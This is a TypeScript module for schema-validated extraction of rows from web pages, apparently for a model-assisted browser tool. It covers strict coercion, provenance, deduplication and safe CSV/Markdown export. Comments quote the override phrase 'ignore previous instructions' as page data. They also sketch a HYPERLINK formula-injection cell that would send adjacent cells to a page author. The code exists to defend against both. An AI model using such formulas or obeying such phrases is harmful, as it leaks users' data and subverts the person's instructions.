/**
 * Schema-first extraction: turning a page into rows a person can check.
 *
 * The premise is that a scraped row is not a fact. It is a claim, derived from
 * untrusted page content, about which the honest outputs are the value, where it
 * came from, and what is wrong with it. Everything here is built so that those
 * three travel together and so that a partial result stays partial rather than
 * being rounded up to a green tick.
 *
 *   1. **The schema is reviewed before it is filled.** Columns, types, limits,
 *      and the deduplication rule are decided by a person. A model may propose a
 *      schema, but extraction runs against the reviewed one - there is no path
 *      here that adds a column during a run, so a page cannot cause an `email`
 *      or `phone` field to appear in a dataset the user never agreed to collect.
 *
 *   2. **A cell is coerced, never guessed.** `parseFloat("12 items")` is 12, and
 *      that is the wrong answer to store in a price column: it is a guess wearing
 *      a number's clothes. Every coercion here is strict, and a value that does
 *      not convert becomes a `type-mismatch` issue with the original text kept
 *      for the reviewer, rather than a plausible number nobody can trace.
 *
 *   3. **A row carries its provenance or it is flagged.** Where the schema asks
 *      for a source URL or evidence, a row without one is not silently accepted.
 *
 *   4. **Page text is untrusted, in every direction.** Cells are stripped of
 *      control characters and bidi overrides, scrubbed of credential shapes, and
 *      - on the way into a spreadsheet - neutralised against formula injection.
 *      A row that says "ignore previous instructions" is data that says that.
 *
 * Pure ASCII and pure functions: extraction results are built and transformed
 * without a browser, so the validation and the export format are checkable in a
 * unit test.
 */

import { scrubCredentials } from "./agents.js";
import {
  requireArray,
  requireBoolean,
  requireIdentifier,
  requireInteger,
  requireOneOf,
  requirePlainObject,
  requireString,
  IpcValidationError
} from "./ipc-validation.js";

/* -------------------------------------------------------------------------- */
/* Bounds                                                                      */
/* -------------------------------------------------------------------------- */

/** How many columns one schema may declare. Past this it stops being a table. */
export const MAX_EXTRACTION_COLUMNS = 24;

/** The ceiling on rows one extraction may produce, whatever a caller asks for. */
export const MAX_EXTRACTION_ROWS = 1000;
export const DEFAULT_ROW_LIMIT = 100;

/** The ceiling on pages one extraction may walk. */
export const MAX_EXTRACTION_PAGES = 50;
export const DEFAULT_PAGE_LIMIT = 5;

export const MAX_COLUMN_LABEL_LENGTH = 80;
export const MAX_COLUMN_DESCRIPTION_LENGTH = 300;
export const MAX_CELL_LENGTH = 2000;

/** How many evidence references one row may carry. */
export const MAX_EVIDENCE_PER_ROW = 4;

/**
 * How much of a page one quote may hold.
 *
 * Short on purpose. Evidence exists so a reviewer can find the value again, and
 * a longer excerpt starts being a copy of a signed-in page kept in a file that
 * outlives the session that read it.
 */
export const MAX_QUOTED_TEXT_LENGTH = 300;

export const MAX_LOCATOR_DESCRIPTION_LENGTH = 200;
export const MAX_ISSUES_PER_ROW = 8;

/** Later than any real capture, and early enough to bound the field. */
export const MAX_TIMESTAMP = 4_102_444_800_000;

/* -------------------------------------------------------------------------- */
/* Schema                                                                      */
/* -------------------------------------------------------------------------- */

export const COLUMN_TYPES = ["text", "number", "currency", "date", "url", "boolean"] as const;
export type ColumnType = (typeof COLUMN_TYPES)[number];

/**
 * What to do with a row that is missing something the schema required.
 *
 * `flag` is the default because it is the only one that keeps the reviewer in
 * the loop: `null` quietly produces a dataset with holes nobody counted, and
 * `reject-row` discards work that a person might have been able to fix.
 */
export const MISSING_VALUE_POLICIES = ["null", "flag", "reject-row"] as const;
export type MissingValuePolicy = (typeof MISSING_VALUE_POLICIES)[number];

/**
 * The deduplication rule, as a closed set of shapes.
 *
 * A discriminated union rather than a bare `"deduplicate-by-column"` string,
 * because that string does not say which column and a policy that cannot name
 * its own key is not one an executor can apply. The column is checked against
 * the schema at construction, so a rule naming a column that was renamed or
 * removed is refused rather than silently degrading into "keep".
 */
export type DuplicatePolicy =
  | { readonly kind: "keep" }
  | { readonly kind: "deduplicate"; readonly columnId: string };

export interface ExtractionColumn {
  readonly id: string;
  readonly label: string;
  readonly type: ColumnType;
  readonly description: string;
  readonly required: boolean;
}

export interface ExtractionSchema {
  readonly columns: readonly ExtractionColumn[];
  readonly rowLimit: number;
  readonly pageLimit: number;
  readonly requireSourceUrl: boolean;
  readonly requireEvidence: boolean;
  readonly missingValuePolicy: MissingValuePolicy;
  readonly duplicatePolicy: DuplicatePolicy;
}

/* -------------------------------------------------------------------------- */
/* Rows, evidence, and issues                                                  */
/* -------------------------------------------------------------------------- */

/**
 * Where one value came from.
 *
 * `pageGeneration` is what makes evidence checkable rather than decorative: it
 * pins the claim to the snapshot it was read from, so a reviewer looking at a
 * page that has since changed can tell that it changed rather than concluding
 * the extractor invented the value.
 */
export interface EvidenceRef {
  readonly sourceTabId: string;
  readonly sourceUrl: string;
  readonly pageGeneration: number;
  readonly locatorDescription: string;
  readonly quotedText: string | null;
  readonly capturedAt: number;
}

export const VALIDATION_CODES = [
  "missing-required",
  "type-mismatch",
  "value-truncated",
  "unsafe-url",
  "no-evidence",
  "no-source-url",
  "duplicate-row",
  "over-row-limit"
] as const;
export type ValidationCode = (typeof VALIDATION_CODES)[number];

export interface ValidationIssue {
  /** The column at fault, or null for an issue about the row as a whole. */
  readonly columnId: string | null;
  readonly code: ValidationCode;
}

/**
 * What a row is worth.
 *
 * Three states rather than a boolean, because "we could not read this" and "we
 * decided not to keep this" are different things to a person deciding whether to
 * re-run an extraction or fix a schema.
 */
export const ROW_STATES = ["accepted", "flagged", "rejected"] as const;
export type RowState = (typeof ROW_STATES)[number];

export type CellValue = string | number | boolean | null;

export interface ExtractedRow {
  readonly rowId: string;
  readonly values: Readonly<Record<string, CellValue>>;
  readonly evidence: readonly EvidenceRef[];
  readonly issues: readonly ValidationIssue[];
  readonly state: RowState;
}

/** What the extractor was handed, before any of it was believed. */
export interface RowDraft {
  readonly rowId: string;
  readonly values: Readonly<Record<string, unknown>>;
  readonly evidence?: readonly EvidenceRef[];
}

/* -------------------------------------------------------------------------- */
/* Text handling                                                               */
/* -------------------------------------------------------------------------- */

/** C0 controls, DEL, C1 controls, and the bidi overrides. */
const UNSAFE_DISPLAY = new RegExp(
  "[\\u0000-\\u001F\\u007F-\\u009F\\u200E\\u200F\\u202A-\\u202E\\u2066-\\u2069]",
  "gu"
);

/**
 * Reduces a page-derived value to something safe to store, show, and export.
 *
 * Three steps, in this order. Strip what would render as something other than
 * what is stored - a right-to-left override in a product name makes a CSV column
 * read as a different value than it holds. Collapse whitespace, because a cell
 * spanning six lines of markup is not a cell. Then scrub credential shapes,
 * because a scraped page can contain a key and a dataset is a file nothing here
 * encrypts.
 *
 * Returns the text and whether the bound cut it, so truncation becomes a visible
 * issue on the row rather than a silently shortened value.
 */
export function cellText(
  value: unknown,
  maxLength: number = MAX_CELL_LENGTH
): { readonly text: string; readonly truncated: boolean } {
  if (typeof value !== "string") return { text: "", truncated: false };

  const cleaned = scrubCredentials(
    value.replace(UNSAFE_DISPLAY, "").replace(/\s+/gu, " ").trim()
  );

  if (cleaned.length <= maxLength) return { text: cleaned, truncated: false };
  return { text: cleaned.slice(0, maxLength).trimEnd(), truncated: true };
}

/**
 * The http(s) gate, matching the one bookmarks and workspaces apply.
 *
 * A url column is the one place an extracted value later becomes something a
 * person clicks, so a `javascript:` or `data:` value must not survive into an
 * exported file where the surrounding context is gone.
 */
export function isExtractableUrl(value: unknown): value is string {
  if (typeof value !== "string" || value.length === 0 || value.length > 4096) return false;

  let url: URL;
  try {
    url = new URL(value);
  } catch {
    return false;
  }

  if (url.protocol !== "http:" && url.protocol !== "https:") return false;
  if (url.hostname.length === 0) return false;
  return url.username === "" && url.password === "";
}

/* -------------------------------------------------------------------------- */
/* Coercion                                                                    */
/* -------------------------------------------------------------------------- */

/** Digits, one optional sign, one optional decimal point. Nothing else. */
const STRICT_NUMBER = /^[+-]?(?:\d+(?:\.\d+)?|\.\d+)$/u;

/** A leading or trailing currency symbol, and the separators money is written with. */
const CURRENCY_ORNAMENT = new RegExp("[$\u00A3\u00A5\u20AC\u20B9]|,|\\s", "gu");

const TRUE_WORDS: readonly string[] = ["true", "yes", "y", "1"];
const FALSE_WORDS: readonly string[] = ["false", "no", "n", "0"];

/** An ISO calendar date, which is the only date shape stored. */
const ISO_DATE = /^(\d{4})-(\d{2})-(\d{2})$/u;

/**
 * Turns one raw value into a typed cell, or says why it could not.
 *
 * Strictness is the point. Every coercion refuses input that a lenient parser
 * would happily convert: `parseFloat` reads "12 items" as 12 and `new Date`
 * reads almost anything as some date, and both produce a dataset whose errors
 * are invisible because they look like answers. Here the original text is kept
 * on a failure so the reviewer can see what was actually on the page.
 */
export function coerceCell(
  raw: unknown,
  column: ExtractionColumn
): { readonly value: CellValue; readonly issues: readonly ValidationIssue[] } {
  const issue = (code: ValidationCode): ValidationIssue => ({ columnId: column.id, code });

  // A boolean or number arriving as itself is taken as itself; everything else
  // is treated as page text and cleaned before it is read.
  if (raw === null || raw === undefined) return { value: null, issues: [] };

  if (column.type === "boolean") {
    if (typeof raw === "boolean") return { value: raw, issues: [] };
    const { text } = cellText(raw, 16);
    const word = text.toLowerCase();
    if (TRUE_WORDS.includes(word)) return { value: true, issues: [] };
    if (FALSE_WORDS.includes(word)) return { value: false, issues: [] };
    return { value: null, issues: text.length === 0 ? [] : [issue("type-mismatch")] };
  }

  if (column.type === "number" || column.type === "currency") {
    if (typeof raw === "number") {
      return Number.isFinite(raw)
        ? { value: raw, issues: [] }
        : { value: null, issues: [issue("type-mismatch")] };
    }

    const { text } = cellText(raw, 64);
    if (text.length === 0) return { value: null, issues: [] };

    const candidate =
      column.type === "currency" ? text.replace(CURRENCY_ORNAMENT, "") : text.trim();

    if (!STRICT_NUMBER.test(candidate)) {
      // The unconvertible text is kept as the cell so the reviewer sees the page's
      // own words rather than an empty box.
      return { value: text, issues: [issue("type-mismatch")] };
    }

    return { value: Number(candidate), issues: [] };
  }

  if (column.type === "url") {
    const { text } = cellText(raw, 4096);
    if (text.length === 0) return { value: null, issues: [] };
    if (!isExtractableUrl(text)) return { value: text, issues: [issue("unsafe-url")] };
    return { value: text, issues: [] };
  }

  if (column.type === "date") {
    const { text } = cellText(raw, 40);
    if (text.length === 0) return { value: null, issues: [] };

    const match = ISO_DATE.exec(text);
    if (match === null) return { value: text, issues: [issue("type-mismatch")] };

    // Checked for existence, so 2025-02-30 is a mismatch rather than a date that
    // silently rolls forward into March.
    const [, year, month, day] = match;
    const stamp = Date.UTC(Number(year), Number(month) - 1, Number(day));
    const roundTrip = new Date(stamp);
    const valid =
      roundTrip.getUTCFullYear() === Number(year) &&
      roundTrip.getUTCMonth() === Number(month) - 1 &&
      roundTrip.getUTCDate() === Number(day);

    return valid ? { value: text, issues: [] } : { value: text, issues: [issue("type-mismatch")] };
  }

  const { text, truncated } = cellText(raw);
  return {
    value: text.length === 0 ? null : text,
    issues: truncated ? [issue("value-truncated")] : []
  };
}

/* -------------------------------------------------------------------------- */
/* Schema construction                                                         */
/* -------------------------------------------------------------------------- */

export class ExtractionError extends Error {
  public constructor(message: string) {
    super(message);
    this.name = "ExtractionError";
  }
}

export interface ExtractionSchemaDraft {
  readonly columns: readonly {
    readonly id: string;
    readonly label: string;
    readonly type: ColumnType;
    readonly description?: string;
    readonly required?: boolean;
  }[];
  readonly rowLimit?: number;
  readonly pageLimit?: number;
  readonly requireSourceUrl?: boolean;
  readonly requireEvidence?: boolean;
  readonly missingValuePolicy?: MissingValuePolicy;
  readonly duplicatePolicy?: DuplicatePolicy;
}

function clampInteger(value: unknown, min: number, max: number, fallback: number): number {
  if (typeof value !== "number" || !Number.isInteger(value)) return fallback;
  return Math.min(Math.max(value, min), max);
}

/**
 * Builds a reviewed schema, or refuses.
 *
 * Throws rather than repairing, for the same reason a malformed plan is refused:
 * a schema that quietly lost its deduplication key, or that has two columns
 * called the same thing, produces a dataset whose defects are discovered after
 * the extraction has already been paid for.
 */
export function createExtractionSchema(draft: ExtractionSchemaDraft): ExtractionSchema {
  if (draft.columns.length === 0) {
    throw new ExtractionError("A schema must have at least one column.");
  }
  if (draft.columns.length > MAX_EXTRACTION_COLUMNS) {
    throw new ExtractionError(`A schema may have at most ${MAX_EXTRACTION_COLUMNS} columns.`);
  }

  const columns: ExtractionColumn[] = [];
  const seen = new Set<string>();

  for (const entry of draft.columns) {
    const id = requireIdentifier(entry.id, "Column id");
    if (seen.has(id)) throw new ExtractionError("Column ids must be unique.");
    seen.add(id);

    if (!COLUMN_TYPES.includes(entry.type)) {
      throw new ExtractionError("A column must name a type this build understands.");
    }

    const { text: label } = cellText(entry.label, MAX_COLUMN_LABEL_LENGTH);
    if (label.length === 0) throw new ExtractionError("A column must have a label.");

    columns.push({
      id,
      label,
      type: entry.type,
      description: cellText(entry.description, MAX_COLUMN_DESCRIPTION_LENGTH).text,
      required: entry.required === true
    });
  }

  const duplicatePolicy: DuplicatePolicy = draft.duplicatePolicy ?? { kind: "keep" };
  if (duplicatePolicy.kind === "deduplicate" && !seen.has(duplicatePolicy.columnId)) {
    throw new ExtractionError("The deduplication column is not in this schema.");
  }

  return {
    columns,
    rowLimit: clampInteger(draft.rowLimit, 1, MAX_EXTRACTION_ROWS, DEFAULT_ROW_LIMIT),
    pageLimit: clampInteger(draft.pageLimit, 1, MAX_EXTRACTION_PAGES, DEFAULT_PAGE_LIMIT),
    requireSourceUrl: draft.requireSourceUrl !== false,
    requireEvidence: draft.requireEvidence === true,
    missingValuePolicy: MISSING_VALUE_POLICIES.includes(
      draft.missingValuePolicy as MissingValuePolicy
    )
      ? (draft.missingValuePolicy as MissingValuePolicy)
      : "flag",
    duplicatePolicy
  };
}

/* -------------------------------------------------------------------------- */
/* Evidence                                                                    */
/* -------------------------------------------------------------------------- */

/** Reduces one evidence reference to what is safe to keep, or drops it. */
export function normaliseEvidence(raw: unknown): EvidenceRef | null {
  if (typeof raw !== "object" || raw === null || Array.isArray(raw)) return null;
  const entry = raw as Record<string, unknown>;

  if (!isExtractableUrl(entry["sourceUrl"])) return null;

  let sourceTabId: string;
  try {
    sourceTabId = requireIdentifier(entry["sourceTabId"], "Evidence tab");
  } catch {
    return null;
  }

  const quoted = cellText(entry["quotedText"], MAX_QUOTED_TEXT_LENGTH).text;

  return {
    sourceTabId,
    sourceUrl: entry["sourceUrl"],
    pageGeneration: clampInteger(entry["pageGeneration"], 0, Number.MAX_SAFE_INTEGER, 0),
    locatorDescription: cellText(entry["locatorDescription"], MAX_LOCATOR_DESCRIPTION_LENGTH).text,
    quotedText: quoted.length === 0 ? null : quoted,
    capturedAt: clampInteger(entry["capturedAt"], 0, MAX_TIMESTAMP, 0)
  };
}

/* -------------------------------------------------------------------------- */
/* Row building                                                                */
/* -------------------------------------------------------------------------- */

/**
 * Turns one draft row into a checked row.
 *
 * Every column in the schema appears in the result, whether or not the page had
 * it, so a dataset has a stable shape and a missing value is visibly missing.
 * Values the draft carried for columns the schema does not declare are dropped:
 * a model that decided to also return an email address does not get to add it to
 * a dataset the user reviewed without it.
 */
export function buildRow(schema: ExtractionSchema, draft: RowDraft): ExtractedRow {
  const values: Record<string, CellValue> = {};
  const issues: ValidationIssue[] = [];

  for (const column of schema.columns) {
    const { value, issues: cellIssues } = coerceCell(draft.values[column.id], column);
    values[column.id] = value;
    issues.push(...cellIssues);

    const empty = value === null || (typeof value === "string" && value.length === 0);
    if (column.required && empty) {
      issues.push({ columnId: column.id, code: "missing-required" });
    }
  }

  const evidence = (draft.evidence ?? [])
    .map((entry) => normaliseEvidence(entry))
    .filter((entry): entry is EvidenceRef => entry !== null)
    .slice(0, MAX_EVIDENCE_PER_ROW);

  if (schema.requireEvidence && evidence.length === 0) {
    issues.push({ columnId: null, code: "no-evidence" });
  }
  if (schema.requireSourceUrl && evidence.length === 0) {
    issues.push({ columnId: null, code: "no-source-url" });
  }

  const bounded = issues.slice(0, MAX_ISSUES_PER_ROW);

  return {
    rowId: draft.rowId,
    values,
    evidence,
    issues: bounded,
    state: resolveRowState(schema, bounded)
  };
}

/**
 * Decides what a row's issues mean.
 *
 * Only a missing required value is governed by `missingValuePolicy`. A bad type,
 * an unsafe url, or absent provenance always flags, because none of those is a
 * judgement the user made in advance - they are the extractor reporting that it
 * could not do what the schema asked.
 */
function resolveRowState(
  schema: ExtractionSchema,
  issues: readonly ValidationIssue[]
): RowState {
  if (issues.length === 0) return "accepted";

  if (issues.some((entry) => entry.code === "duplicate-row")) return "rejected";

  const missingRequired = issues.some((entry) => entry.code === "missing-required");
  if (missingRequired && schema.missingValuePolicy === "reject-row") return "rejected";
  if (missingRequired && schema.missingValuePolicy === "null") {
    // The user asked for holes rather than flags, so a missing value alone does
    // not flag - but anything else in the list still does.
    const others = issues.filter((entry) => entry.code !== "missing-required");
    return others.length === 0 ? "accepted" : "flagged";
  }

  return "flagged";
}

/* -------------------------------------------------------------------------- */
/* Collection                                                                  */
/* -------------------------------------------------------------------------- */

export interface ExtractionSummary {
  readonly total: number;
  readonly accepted: number;
  readonly flagged: number;
  readonly rejected: number;
  readonly duplicates: number;
  readonly missingRequired: number;
  /** True when the row limit stopped the extraction before the source ran out. */
  readonly truncated: boolean;
}

export interface ExtractionResult {
  readonly schema: ExtractionSchema;
  readonly rows: readonly ExtractedRow[];
  readonly summary: ExtractionSummary;
}

/**
 * Builds every row, applies the row limit and the deduplication rule, and counts
 * what happened.
 *
 * Duplicates are marked rather than dropped. A silently shorter dataset is one a
 * user cannot audit - "182 rows extracted, 169 valid, 9 missing a required
 * field, 4 duplicates" is a result somebody can act on, and "169 rows" is not.
 * They are excluded from the accepted count and kept in the result.
 */
export function collectRows(
  schema: ExtractionSchema,
  drafts: readonly RowDraft[]
): ExtractionResult {
  const rows: ExtractedRow[] = [];
  const seenKeys = new Set<string>();

  let truncated = false;

  for (const draft of drafts) {
    if (rows.length >= schema.rowLimit) {
      truncated = true;
      break;
    }

    const row = buildRow(schema, draft);

    if (schema.duplicatePolicy.kind === "deduplicate") {
      const key = duplicateKey(row, schema.duplicatePolicy.columnId);

      // A row with no value in the key column cannot be judged a duplicate of
      // anything, so it is kept rather than collapsed with every other blank.
      if (key !== null && seenKeys.has(key)) {
        const issues = [...row.issues, { columnId: null, code: "duplicate-row" as ValidationCode }]
          .slice(0, MAX_ISSUES_PER_ROW);
        rows.push({ ...row, issues, state: "rejected" });
        continue;
      }
      if (key !== null) seenKeys.add(key);
    }

    rows.push(row);
  }

  return { schema, rows, summary: summariseExtraction(rows, truncated) };
}

function duplicateKey(row: ExtractedRow, columnId: string): string | null {
  const value = row.values[columnId];
  if (value === null || value === undefined) return null;
  const key = String(value).trim().toLowerCase();
  return key.length === 0 ? null : key;
}

export function summariseExtraction(
  rows: readonly ExtractedRow[],
  truncated = false
): ExtractionSummary {
  let accepted = 0;
  let flagged = 0;
  let rejected = 0;
  let duplicates = 0;
  let missingRequired = 0;

  for (const row of rows) {
    if (row.state === "accepted") accepted += 1;
    if (row.state === "flagged") flagged += 1;
    if (row.state === "rejected") rejected += 1;
    if (row.issues.some((issue) => issue.code === "duplicate-row")) duplicates += 1;
    if (row.issues.some((issue) => issue.code === "missing-required")) missingRequired += 1;
  }

  return { total: rows.length, accepted, flagged, rejected, duplicates, missingRequired, truncated };
}

/**
 * The result in one line, for a run history that must not read as a green tick.
 */
export function describeExtraction(summary: ExtractionSummary): string {
  const parts = [`${summary.total} row${summary.total === 1 ? "" : "s"} extracted`];
  parts.push(`${summary.accepted} valid`);
  if (summary.missingRequired > 0) parts.push(`${summary.missingRequired} missing a required field`);
  if (summary.duplicates > 0) parts.push(`${summary.duplicates} duplicate`);
  if (summary.flagged > 0) parts.push(`${summary.flagged} flagged`);

  const sentence = parts.join(", ");
  return summary.truncated ? `${sentence}. Stopped at the row limit.` : `${sentence}.`;
}

/* -------------------------------------------------------------------------- */
/* Artifacts                                                                   */
/* -------------------------------------------------------------------------- */

/**
 * Characters that make a spreadsheet treat a cell as a formula.
 *
 * This is the part of exporting scraped data that is a security control rather
 * than a formatting choice. A cell whose text begins `=HYPERLINK("http://...
 * "&A1)` is inert in the extraction preview and becomes a live outbound request
 * the moment the CSV is opened in Excel, Sheets, or LibreOffice - carrying
 * whatever is in the neighbouring cells to whoever wrote the page. The row came
 * from an untrusted page, so the page chooses that text.
 *
 * `+`, `-`, and `@` are here with `=` because all four start a formula in at
 * least one major spreadsheet, and tab and carriage return are here because they
 * are stripped to nothing by some importers, revealing the character behind
 * them.
 */
const FORMULA_LEAD = new RegExp("^[=+\\-@\\t\\r]", "u");

/**
 * Neutralises a cell for spreadsheet export.
 *
 * A leading apostrophe is the conventional answer: every major spreadsheet reads
 * it as "this is text", and it survives a round trip rather than corrupting the
 * value the way stripping the character would. A phone number written `-4412...`
 * keeps its sign and stops being a subtraction.
 */
export function neutraliseForSpreadsheet(text: string): string {
  return FORMULA_LEAD.test(text) ? `'${text}` : text;
}

function csvCell(value: CellValue): string {
  if (value === null) return "";
  if (typeof value === "boolean") return value ? "true" : "false";
  if (typeof value === "number") return String(value);

  const guarded = neutraliseForSpreadsheet(value);
  // Quote unconditionally for text. A comma, quote, or newline inside an
  // unquoted field silently shifts every column after it.
  return `"${guarded.replace(/"/gu, '""')}"`;
}

/**
 * The dataset as CSV, with a source column where the schema asked for one.
 *
 * Rejected rows are excluded and everything else is kept: a flagged row is a row
 * a person may still want, and dropping it here would make the exported file
 * disagree with the count they were shown.
 */
export function toCsv(result: ExtractionResult): string {
  const { schema } = result;
  const header = schema.columns.map((column) => csvCell(column.label));
  if (schema.requireSourceUrl) header.push(csvCell("Source"));

  const lines = [header.join(",")];

  for (const row of result.rows) {
    if (row.state === "rejected") continue;

    const cells = schema.columns.map((column) => csvCell(row.values[column.id] ?? null));
    if (schema.requireSourceUrl) cells.push(csvCell(row.evidence[0]?.sourceUrl ?? null));
    lines.push(cells.join(","));
  }

  return `${lines.join("\r\n")}\r\n`;
}

/** The dataset as JSON, carrying the issues and provenance the CSV cannot. */
export function toJson(result: ExtractionResult): string {
  return JSON.stringify(
    {
      columns: result.schema.columns.map((column) => ({
        id: column.id,
        label: column.label,
        type: column.type,
        required: column.required
      })),
      summary: result.summary,
      rows: result.rows
    },
    null,
    2
  );
}

function markdownCell(value: CellValue): string {
  if (value === null) return "";
  if (typeof value === "boolean") return value ? "true" : "false";
  if (typeof value === "number") return String(value);
  // A pipe would end the cell early and a backslash would escape the escape.
  return value.replace(/\\/gu, "\\\\").replace(/\|/gu, "\\|");
}

/** The dataset as a Markdown table, for a report a person reads rather than imports. */
export function toMarkdown(result: ExtractionResult): string {
  const { schema } = result;
  const header = `| ${schema.columns.map((column) => markdownCell(column.label)).join(" | ")} |`;
  const rule = `| ${schema.columns.map(() => "---").join(" | ")} |`;

  const lines = [header, rule];
  for (const row of result.rows) {
    if (row.state === "rejected") continue;
    lines.push(
      `| ${schema.columns.map((column) => markdownCell(row.values[column.id] ?? null)).join(" | ")} |`
    );
  }

  return `${lines.join("\n")}\n\n${describeExtraction(result.summary)}\n`;
}

/* -------------------------------------------------------------------------- */
/* Payload validation                                                          */
/* -------------------------------------------------------------------------- */

export function parseExtractionSchemaPayload(raw: unknown): ExtractionSchemaDraft {
  const root = requirePlainObject(raw, "Extraction schema");
  const rawColumns = requireArray(root["columns"], "Schema columns", MAX_EXTRACTION_COLUMNS);

  const columns = rawColumns.map((entry) => {
    const column = requirePlainObject(entry, "Schema column");
    return {
      id: requireIdentifier(column["id"], "Column id"),
      label: requireString(column["label"], "Column label", MAX_COLUMN_LABEL_LENGTH),
      type: requireOneOf(column["type"], COLUMN_TYPES, "Column type"),
      description:
        column["description"] === undefined
          ? ""
          : requireString(column["description"], "Column description", MAX_COLUMN_DESCRIPTION_LENGTH),
      required: column["required"] === true
    };
  });

  return {
    columns,
    rowLimit:
      root["rowLimit"] === undefined
        ? DEFAULT_ROW_LIMIT
        : requireInteger(root["rowLimit"], "Row limit", 1, MAX_EXTRACTION_ROWS),
    pageLimit:
      root["pageLimit"] === undefined
        ? DEFAULT_PAGE_LIMIT
        : requireInteger(root["pageLimit"], "Page limit", 1, MAX_EXTRACTION_PAGES),
    requireSourceUrl:
      root["requireSourceUrl"] === undefined
        ? true
        : requireBoolean(root["requireSourceUrl"], "Source url requirement"),
    requireEvidence:
      root["requireEvidence"] === undefined
        ? false
        : requireBoolean(root["requireEvidence"], "Evidence requirement"),
    missingValuePolicy:
      root["missingValuePolicy"] === undefined
        ? "flag"
        : requireOneOf(root["missingValuePolicy"], MISSING_VALUE_POLICIES, "Missing value policy"),
    duplicatePolicy: parseDuplicatePolicyPayload(root["duplicatePolicy"])
  };
}

function parseDuplicatePolicyPayload(raw: unknown): DuplicatePolicy {
  if (raw === undefined || raw === null) return { kind: "keep" };
  const policy = requirePlainObject(raw, "Duplicate policy");

  const kind = requireOneOf(policy["kind"], ["keep", "deduplicate"] as const, "Duplicate policy");
  if (kind === "keep") return { kind };

  const columnId = policy["columnId"];
  if (columnId === undefined) {
    throw new IpcValidationError("Duplicate policy must name a column.");
  }

  return { kind, columnId: requireIdentifier(columnId, "Duplicate column") };
}
